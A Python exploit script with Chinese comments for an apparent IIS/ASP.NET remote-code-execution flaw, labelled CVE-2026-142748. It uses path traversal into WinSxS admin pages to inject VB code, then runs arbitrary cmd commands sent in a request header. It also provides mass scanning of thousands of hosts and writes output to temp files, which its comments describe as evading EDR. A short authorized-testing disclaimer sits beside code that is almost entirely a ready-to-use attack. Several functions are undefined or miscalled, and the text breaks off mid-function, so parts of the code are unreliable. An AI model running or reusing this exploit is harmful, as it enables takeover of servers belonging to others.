#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
NemesIIS (CVE-2026-142748) 终极版 Exploit
==========================================

融合来源：
- bdziyi/CVE-2026-142748 —— 实机验证路径表、排序、扫描前过滤、完整子命令、DCS 形态知识
- AabyssZG/NemesIIS-CVE-2026-142748 —— X-C 头传命令、双文件回显、三种注入技术
- cssxn/CVE-2026-142748 —— 反弹 shell 思路
- dinosn/CVE-2026-142748 —— 标记 PoC 基础

核心特性：
- check / exec / shell / rev / scan / paths 六大子命令
- 35 条实机验证路径表，amd64/新系统优先，netfx- 降权
- 扫描前 /nms_probe 过滤，批量跑 1 万目标只花几分钟
- X-C 头传命令（绕过 URL 长度限制），双文件分片回显（%TEMP%\o/%TEMP%\e，避 EDR）
- 三技术自动回退：universal -> page-cookieless -> page
- 自动页面探测，发现已有 VB 页面即走 page 技术
- 仅标准库，Python 3.7+

仅限经书面授权的安全测试。
"""

import argparse
import base64
import csv
import os
import random
import socket
import ssl
import string
import sys
import threading
import time
import urllib.parse
from concurrent.futures import ThreadPoolExecutor, as_completed
import http.server
import socketserver
import subprocess
import platform

# ============================================================================
# 常量
# ============================================================================
U2028 = "\u2028"          # LINE SEPARATOR，充当换行
LS = "\u2028"          # LINE SEPARATOR，用于 bypass 模式
LQ = "\u201c"          # 左弯引号，VB 字符串定界符
RQ = "\u201d"          # 右弯引号

CMD_HEADER = "X-C"
TOKEN_HEADER = "X-NT"
MARKER_HEADER = "X-Marker"
MARKER_VALUE = "hackedhacked"

END_MARKER = "NEMESIIS-END"
OUT_FILE = "o"
ERR_FILE = "e"

PAD = 42                  # 填充 s 的数量
BACK = 14                 # \.. 重复次数（实测必须 14）
TRAV = 8                  # ... 重复次数（实测必须 8）
PATH_LIMIT = 640          # URL path 部分实测上限

SAFE = set(string.ascii_letters + string.digits + "-._~!'()*:,=&;@$")

# 版本优先级：现役 Server 在前，老系统、离线包、netfx- 在后
_OS_RANK = {
    "Server 2025": 0, "Server 2022": 1, "Server 2019": 2,
    "Server 2016": 3, "Win10 1809 (原文 PoC)": 4,
    ".NET 4.8.1 amd64 (cssxn)": 5,
    "离线包 .NET 4.7.2 amd64 (待验证)": 10,
    "离线包 .NET 4.8.1 amd64": 11,
    "离线包 .NET 4.8 amd64 (待验证)": 12,
    "Win7 .NET 4.8 amd64": 13,
    "离线包 .NET 4.8.1 x86": 14,
    "离线包 .NET 4.8 x86": 15,
    "离线包 .NET 4.7.2 x86": 16,
    "离线包 .NET 4.7.1 x86": 17,
    "离线包 .NET 4.7 x86": 17,
    "离线包 .NET 4.6.2 x86": 18,
    "Win8.1/2012R2 .NET 4.8": 19,
    "Win8.1/2012R2 .NET 4.7.2": 20,
    "Win8.1/2012R2 .NET 4.7.1": 21,
    "Win8.1/2012R2 .NET 4.7": 22,
    "Win8.1/2012R2 .NET 4.6.2": 23,
    "Win8/2012 .NET 4.8": 24,
    "Win8/2012 .NET 4.7.2": 25,
    "Win8/2012 .NET 4.7.1": 26,
    "Win8/2012 .NET 4.7": 27,
    "Win8/2012 .NET 4.6.2": 28,
    "netfx2.0 Win10 20H1+ x86": 100,
    "netfx2.0 Win10 20H1+ amd64": 100,
    "netfx2.0 2016/1607 x86": 101,
    "netfx2.0 2016/1607 amd64": 101,
    "netfx2.0 2012R2/8.1 x86": 102,
}

# ============================================================================
# 载体路径表（35 条，实机验证 4 台 Server + 公开 PoC 整理）
# 格式: (相对路径, 系统标识, 架构)
# netfx- 前缀 = .NET 2.0/3.5 组件，仅客户端系统/老系统出现，Server 实测为 0
# 4.0.15805.0 是未压缩 C# 页（4349B，带 MasterPageFile），不可用，已剔除
# 离线包安装后 default.aspx 变 4349B 明文形态，非 DCS 压缩，可能不可用（标注待验证）
# ============================================================================
ALL_PATHS = [
    ("Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75/default.aspx", "Server 2016-2025", "amd64"),
    ("Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d/default.aspx", "Server 2016-2025", "amd64"),
    ("Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe/default.aspx", "Server 2016-2025", "amd64"),
    ("Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f/default.aspx", "Server 2016-2025", "amd64"),
    ("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b/default.aspx", "Server 2016-2025", "x86"),
    ("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3/default.aspx", "Server 2016-2025", "x86"),
    ("Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602/default.aspx", "Server 2016-2025", "amd64"),
    ("Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2/default.aspx", "Server 2016-2025", "amd64"),
    ("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4/default.aspx", "Server 2016-2025", "x86"),
    ("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515/default.aspx", "Server 2016-2025", "x86"),
    ("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353/default.aspx", "Server 2016-2025", "x86"),
    ("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08/default.aspx", "Server 2016-2025", "x86"),
    ("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8/default.aspx", "Server 2016-2025", "x86"),
    ("Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5/default.aspx", "Server 2016-2025", "amd64"),
    ("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb/default.aspx", "Server 2016-2025", "x86"),
    ("Windows/WinSxS/arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9/default.aspx", "Win11 ARM64", "arm64"),
    ("Windows/WinSxS/arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1/default.aspx", "Win11 ARM64", "arm64"),
    ("Windows/WinSxS/arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02/default.aspx", "Win11 ARM64", "arm64"),
    ("Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a/default.aspx", "Server 2016-2025", "amd64"),
    ("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90/default.aspx", "Server 2016-2025", "x86"),
    ("Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649/default.aspx", "Server 2016-2025", "amd64"),
    ("Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c/default.aspx", "Server 2016-2025", "amd64"),
    ("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f/default.aspx", "Server 2016-2025", "x86"),
    ("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22/default.aspx", "Server 2016-2025", "x86"),
    ("Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0/default.aspx", "Server 2016-2025", "amd64"),
    ("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6/default.aspx", "Server 2016-2025", "x86"),
    ("Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a/default.aspx", "Server 2016-2025", "amd64"),
    ("Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397/default.aspx", "Server 2016-2025", "amd64"),
    ("Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49/default.aspx", "Server 2016-2025", "amd64"),
    ("Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c/default.aspx", "Server 2016-2025", "amd64"),
    ("Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd/default.aspx", "Server 2016-2025", "amd64"),
    ("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780/default.aspx", "Server 2016-2025", "x86"),
    ("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d/default.aspx", "Server 2016-2025", "x86"),
    ("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f/default.aspx", "Server 2016-2025", "x86"),
    ("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672/default.aspx", "Server 2016-2025", "x86"),
    ("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3/default.aspx", "Server 2016-2025", "x86"),
    ("Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6/default.aspx", "Server 2016-2025", "amd64"),
    ("Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13/default.aspx", "Server 2016-2025", "amd64"),
    ("Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5/default.aspx", "Server 2016-2025", "amd64"),
    ("Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8/default.aspx", "Server 2016-2025", "amd64"),
    ("Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39/default.aspx", "Server 2016-2025", "amd64"),
    ("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc/default.aspx", "Server 2016-2025", "x86"),
    ("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819/default.aspx", "Server 2016-2025", "x86"),
    ("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb/default.aspx", "Server 2016-2025", "x86"),
    ("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee/default.aspx", "Server 2016-2025", "x86"),
    ("Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f/default.aspx", "Server 2016-2025", "x86"),
    ("Windows/WinSxS/amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808/default.aspx", "netfx2.0 Win10 20H1+ amd64", "amd64"),
    ("Windows/WinSxS/amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994/default.aspx", "netfx2.0 Win10 20H1+ amd64", "amd64"),
    ("Windows/WinSxS/x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_fae7ec4908907629/default.aspx", "netfx2.0 Win10 20H1+ x86", "x86"),
    ("Windows/WinSxS/x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a/default.aspx", "netfx2.0 Win10 20H1+ x86", "x86"),
    ("Windows/WinSxS/x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_96dbb48be4b4810e/default.aspx", "netfx2.0 Win10 20H1+ x86", "x86"),
]

# 常见已存在的 VB 页面（供 page / page-cookieless 技术尝试）
PAGE_PROBE_PATHS = [
    "/v.aspx", "/compile.aspx", "/test.aspx", "/default.aspx", "/index.aspx",
    "/owa/auth/logon.aspx", "/aspnet_client/default.aspx",
    "/iisstart.aspx", "/welcome.aspx", "/admin.aspx", "/manage.aspx",
]

MARKER_LINES = [
    "Dim r=HttpContext.Current.Response",
    "r.Headers(" + LQ + MARKER_HEADER + RQ + ")=" + LQ + MARKER_VALUE + RQ,
    "r.End",
]

# 双标记：Header (X-Marker) + Body (X-Out base64)
MARKER_LINES_DUAL = [
    "Dim r=HttpContext.Current.Response",
    "r.Headers(" + LQ + MARKER_HEADER + RQ + ")=" + LQ + MARKER_VALUE + RQ,
    "r.Write(" + LQ + "NEMESIIS-RCE:" + RQ + " & " + LQ + TOKEN_HEADER + RQ + ")  'token",
    "r.End",
]

# 带错误捕获的标记行（X-Err 头）
MARKER_LINES_WITH_ERR = [
    "Dim r=HttpContext.Current.Response",
    "r.Headers(" + LQ + MARKER_HEADER + RQ + ")=" + LQ + MARKER_VALUE + RQ,
    "r.End",
    "Catch ex As Exception",
    "Dim r = HttpContext.Current.Response",
    "r.Headers(" + LQ + "X-Err" + RQ + ") = ex.Message",
    "r.End",
]

# ============================================================================
# Bypass 模式：iisniper 风格多 token/quote/separator 组合尝试
# ============================================================================
TOKENS = ["(X(A))", "(S(A))", "(F(A))", "(A(A))"]
QUOTES = [LQ, RQ, "%u201d"]  # U+201C, U+201D, U+FF02
SEPS = [LS, "%u2029"]  # LINE SEPARATOR, PARAGRAPH SEPARATOR
DOUBLES = [False, True]  # 双重 URL 编码

def build_path_universal_multi(vb_lines, target_rel, query, nonce, dots=TRAV, max_segment=PATH_LIMIT, technique="universal"):
    """构造带多组合尝试的路径（bypass 模式）"""
    for q in QUOTES:
        for s in SEPS:
            for dbl in DOUBLES:
                lines = ["\"" + q + ",1)" + s, "#If P=0", "End Sub", "Shared Sub New"]
                lines += vb_lines
                lines += ["End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf", s + "'" + nonce]
                payload = s.join(lines)
                check_segment(payload)
                enc_payload = pct(payload)
                components = target_rel.split("/")
                pathinfo_depth = 1 + dots + len(components) + 1
                path = (
                    "/(X(A))/" + pct(enc_payload)
                    + "/..." * dots + "/" + target_rel
                    + "/" + "s" * PAD + "/..?" + "\\.." * pathinfo_depth
                    + "?" + query
                )
                yield path

def enc(text):
    out = []
    for ch in text:
        if ch in SAFE:
            out.append(ch)
        else:
            for byte in ch.encode("utf-8"):
                out.append("%%%02X" % byte)
    return "".join(out)


def _decode(b):
    for encoding in ("utf-8", "gbk"):
        try:
            return b.decode(encoding)
        except UnicodeDecodeError:
            continue
    return b.decode("utf-8", "replace")


def explain(status, body_text=""):
    """mainaamos 风格：把 HTTP 状态/响应体翻译成人话。"""
    body = body_text or ""
    if "400" in status:
        return "400 - 被拒绝：已打补丁，或 WAF/代理/请求验证拦截"
    if "404" in status:
        return ("404 - 遍历未落到页面：WinSxS 目录名不匹配，或 targetFramework >= 4.6.2 "
                "(旧式路径处理已关闭)")
    if "500" in status and ("Compilation" in body or "Compiler Error" in body):
        return "500 - 页面编译但载荷失败：最常见原因是 '<compilation debug=\"true\"/>' 或 .cctor 缓存"
    if "500" in status:
        return "500 - 页面被解析但编译/执行出错：可能载荷未编译通过，或目标已打补丁"
    if "403" in status:
        return "403 - 过滤器/访问策略/负载均衡器拦截"
    return "未知响应：%s" % status


def eprint(*a, **kw):
    print(*a, file=sys.stderr, **kw)


def ordered_paths(prefer_arch=None):
    """排序：amd64 优先、新系统优先、netfx- 降权到最后"""
    def key(item):
        path, os_name, arch = item
        score = -100 if arch == "amd64" else 0
        if prefer_arch and arch != prefer_arch:
            score += 50
        score += _OS_RANK.get(os_name, 20) * 10
        if "_netfx-aspnet" in path:
            score += 500
        return score
    return [p for p, _o, _a in sorted(ALL_PATHS, key=key)]


# ============================================================================
# 核心类
# ============================================================================
class NemesIIS:
    def __init__(self, target, verbose=False, timeout=20, proxy=None):
        if "://" not in target:
            target = "http://" + target
        u = urllib.parse.urlsplit(target)
        if not u.hostname:
            raise ValueError("目标格式不对: %s" % target)
        self.host = u.hostname
        self.tls = u.scheme == "https"
        self.port = u.port or (443 if self.tls else 80)
        self.verbose = verbose
        self.timeout = timeout
        self.proxy = proxy
        self.counter = 0
        self.target_file = None
        self._resolved = False
        self.found_page = None
        self.found_technique = None

    @property
    def url(self):
        return "%s://%s:%d" % ("https" if self.tls else "http", self.host, self.port)

    # -- URL 构造 ----------------------------------------------------------
    def _build_segment(self, vb_lines, nonce, colon=True):
        head = (":" if colon else "") + RQ + ",1)"
        lines = [head, "#If P=0", "End Sub", "Shared Sub New"]
        lines += vb_lines
        lines += ["End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf", U2028 + "'" + nonce]
        payload = U2028.join(lines)
        self._check_segment(payload)
        return payload

    def _check_segment(self, segment):
        for bad in ("/", "?", "\r", "\n", "\x00"):
            if bad in segment:
                raise ValueError("payload contains forbidden character %r" % bad)
        if '"' in segment:
            raise ValueError("payload contains an ASCII double quote")

    def build_universal(self, vb_lines, query, nonce, dots=TRAV, max_segment=PATH_LIMIT):
        colon = True
        segment = self._build_segment(vb_lines, nonce, colon)
        if len(segment) > max_segment:
            raise SystemExit("[!] 注入段长 %d > %d" % (len(segment), max_segment))
        components = self.target_file.split("/")
        pathinfo_depth = 1 + dots + len(components) + 1
        return (
            "/(X(A))/" + enc(segment)
            + "/..." * dots + "/" + self.target_file
            + "/" + "s" * PAD + "/..?" + "\\.." * pathinfo_depth
            + "?" + query
        )

    def build_page_cookieless(self, vb_lines, query, nonce, page, max_segment=PATH_LIMIT):
        colon = True
        segment = self._build_segment(vb_lines, nonce, colon)
        if len(segment) > max_segment:
            raise SystemExit("[!] 注入段长 %d > %d" % (len(segment), max_segment))
        parts = page.strip("/").split("/")
        pathinfo_depth = 1 + 1 + len(parts) + 1
        return (
            "/(X(A))/" + enc(segment)
            + "/..." + "/" + "/".join(parts)
            + "/" + "s" * PAD + "/..?" + "\\.." * pathinfo_depth
            + "?" + query
        )

    def build_page(self, vb_lines, query, nonce, page, min_segment=250, max_segment=PATH_LIMIT):
        colon = False
        raw = self._build_segment(vb_lines, nonce, colon)
        segment = "A" * max(0, min_segment - len(raw)) + raw
        if len(segment) > max_segment:
            raise SystemExit("[!] 注入段长 %d > %d" % (len(segment), max_segment))
        return (
            "/" + enc(segment)
            + "/..%20/" + page.lstrip("/")
            + "?" + query
        )

    # -- cssxn / iis2shell 风格：把 VB 源码拆成多个目录段（每段 ≤ SEG_MAX）
    #    支持长载荷（>258 字符），绕过 http.sys 单段长度限制
    # --
    SEG_MAX = 240   # 单个目录名段上限（留边）

    def head_segments(self, lines):
        """把 VB 源码拆成多个目录段，每段 ≤ SEG_MAX 字符。

        段间用反斜杠换行：段尾补 "'" 注释，下一段以 U+2028 开头，
        反斜杠落在注释里不会破坏 VB 语法。
        """
        segments, cur = [], ""
        for idx, line in enumerate(lines):
            first_of_segment = cur == ""
            piece = ("" if first_of_segment else U2028) + line
            if cur and len(cur) + len(piece) + 1 > self.SEG_MAX:
                segments.append(cur + "'")
                cur = U2028 + line
            else:
                cur += piece
        segments.append(cur)
        return segments

    def build_segment_path(self, vb_lines, nonce, page_path, dots=None, base="", max_segment=PATH_LIMIT, spads=None):
        """构造分段路径（iis2shell 风格）。

        把 VB 源码拆成多个目录段，拼在 /(X(A))<base>/<seg1>/<seg2>/.../.../.../WinSxS/...
        动态计算 dots（根据段数）和 spad（自动 sweep 多个填充值）。
        """
        segments = self.head_segments(vb_lines)
        if dots is None:
            dots = max(TRAV, 2 + len(segments) + 3)

        # 尝试多个 spad 填充值（capyplivl 风格 sweep）
        if spads is None:
            spads = [PAD] + [n for n in range(0, 61) if n != PAD]

        k = len(segments) + dots + 5  # payload + ... + Windows + WinSxS + 目录 + default.aspx + ? 的 pathinfo
        for spad in spads:
            enc = "/".join(
                urllib.parse.quote(s, safe="(),'=:._+")
                for s in segments
            )
            path = (
                "/(X/A)" + base + "/" + enc
                + "/..." * dots + "/Windows/WinSxS/" + page_path
                + "/default.aspx/" + "s" * (3 * k)
                + "/..?" + "\\\\.." * k + "?x"
            )
            if len(path) <= max_segment:
                return path, spad
        # 所有 spad 都超长，返回最短的那个（可能仍超长，由调用方处理）
        return path, spads[0]
    def send(self, path, headers=None, timeout=None, proxy=None):
        if proxy:
            # 解析代理
            if not proxy.startswith("http://"):
                proxy = "http://" + proxy
            parsed = urllib.parse.urlsplit(proxy)
            proxy_host = parsed.hostname
            proxy_port = parsed.port or 8080
            
            if self.tls:
                # HTTPS 走 CONNECT 隧道
                s = socket.create_connection((proxy_host, proxy_port), timeout=timeout or self.timeout)
                connect_req = ("CONNECT %s:%d HTTP/1.1\r\nHost: %s:%d\r\n\r\n" 
                              % (self.host, self.port, self.host, self.port)).encode("latin-1")
                s.sendall(connect_req)
                # 读取 CONNECT 响应
                resp = b""
                while b"\r\n\r\n" not in resp:
                    chunk = s.recv(4096)
                    if not chunk:
                        break
                    resp += chunk
                # 建立 TLS
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                s = ctx.wrap_socket(s, server_hostname=self.host)
            else:
                # HTTP 直接走代理
                s = socket.create_connection((proxy_host, proxy_port), timeout=timeout or self.timeout)
                path = "http://%s:%d%s" % (self.host, self.port, path)
        else:
            # 直连
            s = socket.create_connection((self.host, self.port), timeout=timeout or self.timeout)
            if self.tls:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                s = ctx.wrap_socket(s, server_hostname=self.host)

        try:
            req = ("GET %s HTTP/1.1\r\nHost: %s\r\nConnection: close\r\n" % (path, self.host))
            for k, v in (headers or {}).items():
                req += "%s: %s\r\n" % (k, v)
            req += "\r\n"
            s.sendall(req.encode("latin-1"))
            data = b""
            while True:
                try:
                    d = s.recv(65536)
                except socket.timeout:
                    break
                if not d:
                    break
                data += d
        finally:
            try:
                s.close()
            except OSError:
                pass
        head, _, body = data.partition(b"\r\n\r\n")
        status, hdrs = 0, {}
        if head.startswith(b"HTTP/"):
            lines = head.decode("latin-1", "replace").split("\r\n")
            try:
                status = int(lines[0].split()[1])
            except (IndexError, ValueError):
                pass
            for ln in lines[1:]:
                if ":" in ln:
                    k, _, v = ln.partition(":")
                    hdrs[k.strip().lower()] = v.strip()
        # chunked 解码
        if b"transfer-encoding: chunked" in head.lower():
            out, pos = [], 0
            while pos < len(body):
                e = body.find(b"\r\n", pos)
                if e < 0:
                    break
                try:
                    size = int(body[pos:e].split(b";")[0], 16)
                except ValueError:
                    break
                if size == 0:
                    break
                out.append(body[e + 2:e + 2 + size])
                pos = e + 2 + size + 2
            body = b"".join(out)
        # 解析 X-Err 头（iisniper 风格：错误信息放在 X-Err 头）
        self.last_error = hdrs.get("x-err", "")
        return status, body, hdrs

    # -- 载体解析 ----------------------------------------------------------
    def resolve(self, prefer_arch=None):
        """按路径表挨个试，命中即锁定。返回 bool。"""
        if self._resolved:
            return True
        cands = ordered_paths(prefer_arch)
        eprint("[*] 枚举载体路径（%d 条）..." % len(cands))
        for i, f in enumerate(cands, 1):
            self.target_file = f
            nonce = "%08x" % random.randint(0, 0xffffffff)
            token = "%032x" % random.getrandbits(128)
            try:
                status, body, headers = self.send(self.build_universal(MARKER_LINES_DUAL, "x", nonce), timeout=3, proxy=self.proxy, headers={TOKEN_HEADER: token})
            except Exception:
                continue
            # 双标记检测：X-Marker 头 + Body 中的 NEMESIIS-RCE:<token>:<hostname>
            if status == 200:
                # 检查 X-Marker 头
                marker_ok = headers.get(MARKER_HEADER.lower()) == MARKER_VALUE
                # 检查响应体中的 NEMESIIS-RCE 标记
                body_text = _decode(body)
                body_ok = "NEMESIIS-RCE:" + token + ":" in body_text
                if marker_ok or body_ok:
                    self._resolved = True
                    self.found_technique = "universal"
                    eprint("[+] 载体: %s" % f.split("/")[-2])
                    return True
            if self.verbose:
                eprint("    [%d/%d] %s -> %s" % (i, len(cands), f.split("/")[-2][:48], status))
        return False

    def probe_pages(self):
        """探测已存在的 VB 页面，返回找到的第一个"""
        for page in PAGE_PROBE_PATHS:
            try:
                status, body, hdrs = self.send(page, timeout=2, proxy=self.proxy)
                if status == 200:
                    return page
            except OSError:
                continue
        return None

    # -- check -------------------------------------------------------------
    def check(self, prefer_arch=None):
        """完整检测：page-cookieless -> page -> universal (回退)"""
        # Step 1: 先探测现有页面，尝试 page-cookieless / page（成功率最高）
        page = self.probe_pages()
        if page:
            eprint("[*] 页面探测发现: %s，优先尝试 page-cookieless" % page)
            self.found_page = page
            token = "%032x" % random.getrandbits(128)
            nonce = "%08x" % random.randint(0, 0xffffffff)
            body = [
                "Dim r=HttpContext.Current.Response",
                "r.Write(" + LQ + "NEMESIIS-RCE:" + RQ + " & "
                + LQ + TOKEN_HEADER + RQ + ")  'token",
                "r.End",
            ]
            # page-cookieless：把 token 放在 X-NT 头，服务端回显到 body
            status, body_text, hdrs = self.send(
                self.build_page_cookieless(body, "", nonce, page),
                headers={TOKEN_HEADER: token},
                timeout=None, proxy=self.proxy
            )
            if status == 200:
                text = _decode(body_text)
                if "NEMESIIS-RCE:" + token + ":" in text:
                    self._resolved = True
                    self.found_technique = "page-cookieless"
                    return True
            # page (VulnCheck 技术)
            eprint("[*] 尝试 page (VulnCheck)")
            nonce = "%08x" % random.randint(0, 0xffffffff)
            status, body_text, hdrs = self.send(
                self.build_page(body, "", nonce, page),
                headers={TOKEN_HEADER: token},
                timeout=None, proxy=self.proxy
            )
            if status == 200:
                text = _decode(body_text)
                if "NEMESIIS-RCE:" + token + ":" in text:
                    self._resolved = True
                    self.found_technique = "page"
                    return True

        # Step 2: 所有页面都没命中，回退 universal（枚举 WinSxS 目录）
        eprint("[*] 页面探测无可用落点，回退 universal（枚举 WinSxS 目录）")
        if self.resolve(prefer_arch):
            return True

        return False

    # -- exec（带回显） ----------------------------------------------------
    def exec_internal(self, command, eval_mode=False, header_out=False, bypass_mode=False,
                      max_retries=3, max_segment=PATH_LIMIT):
        """执行命令并回显。

        eval_mode: 求值 VB 表达式（capyplivl 风格，ChrW(92)/ChrW(47) 拼接），输出到响应体
        header_out: 输出走响应头 X-O（base64，iis2shell 风格），不依赖响应体
        bypass_mode: 启用 bypass 模式（多 token/quote/separator 组合尝试）
        max_segment: URL 单段长度上限
        """
        if not self._resolved:
            if not self.resolve():
                eprint("[-] 找不到可用的载体路径")
                return None
        nonce = "%08x" % random.randint(0, 0xffffffff)

        if eval_mode:
            # eval 模式：直接求值 VB 表达式（如文件读取）
            expr = command.replace("\\", '" & ChrW(92) & "').replace("/", '" & ChrW(47) & "')
            vb_body = [
                ":" + RQ + ",1)",
                "#If P=0",
                "End Sub",
                "Shared Sub New",
                "Dim r=HttpContext.Current.Response",
                "r.Write(" + expr + ")",
                "r.End",
                "End Sub",
                "Sub R(__ctrl)",
                "#Const P=1",
                "#EndIf",
            ]
            # 从 target_file 提取纯 WinSxS 目录名（去掉 Windows/WinSxS/ 前缀和 /default.aspx 后缀）
            tf = self.target_file
            if tf.startswith("Windows/WinSxS/") and tf.endswith("/default.aspx"):
                winsxs_dir = tf[len("Windows/WinSxS/"):-len("/default.aspx")]
            else:
                winsxs_dir = tf
            path, _spad = self.build_segment_path(vb_body, nonce, winsxs_dir,
                                                  max_segment=max_segment)
            status, _, _ = self.send(path, timeout=None, proxy=self.proxy)
            if status == 200:
                return _decode(body), ""
            return None

        # 命令模式：Shell 执行，输出重定向到 %TEMP%\o.txt，再读回
        spawn_body = [
            "Shell(" + LQ + "cmd" + RQ + " & Chr(32) & Chr(47) & "
            + LQ + "c " + RQ + " & HttpContext.Current.Request.Headers(" + LQ + CMD_HEADER + RQ + "),0)",
            "HttpContext.Current.Response.End",
        ]
        if self.found_technique == "page-cookieless":
            spawn_path = self.build_page_cookieless(spawn_body, "", nonce, self.found_page)
        elif self.found_technique == "page":
            spawn_path = self.build_page(spawn_body, "", nonce, self.found_page)
        else:
            if bypass_mode:
                # bypass 模式：尝试多种 token/quote/separator 组合
                for path in self.build_path_universal_multi(spawn_body, "", nonce, max_segment=max_segment):
                    status, _, _ = self.send(path, headers={CMD_HEADER: command + " > %TEMP%\\\\o.txt 2>&1"}, timeout=None, proxy=self.proxy)
                    if status == 200 or status == 500:
                        break
            else:
                spawn_path = self.build_universal(spawn_body, "", nonce)
